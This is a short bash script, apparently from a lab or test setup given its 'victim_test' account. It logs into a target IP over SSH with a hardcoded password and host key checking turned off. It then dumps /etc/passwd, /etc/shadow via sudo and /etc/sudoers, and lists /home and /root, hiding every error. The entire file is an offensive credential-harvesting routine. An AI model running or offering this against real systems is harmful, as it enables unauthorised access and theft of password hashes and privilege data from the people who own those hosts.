#!/bin/bash
VICTIM_IP=$1
sshpass -p 'Password123!' ssh \
    -o StrictHostKeyChecking=no \
    -o ConnectTimeout=10 \
    victim_test@$VICTIM_IP \
    'cat /etc/passwd 2>/dev/null; \
     sudo cat /etc/shadow 2>/dev/null || true; \
     cat /etc/sudoers 2>/dev/null || true; \
     ls -la /home/ 2>/dev/null; \
     ls -la /root/ 2>/dev/null || true' \
    2>/dev/null || true
exit 0
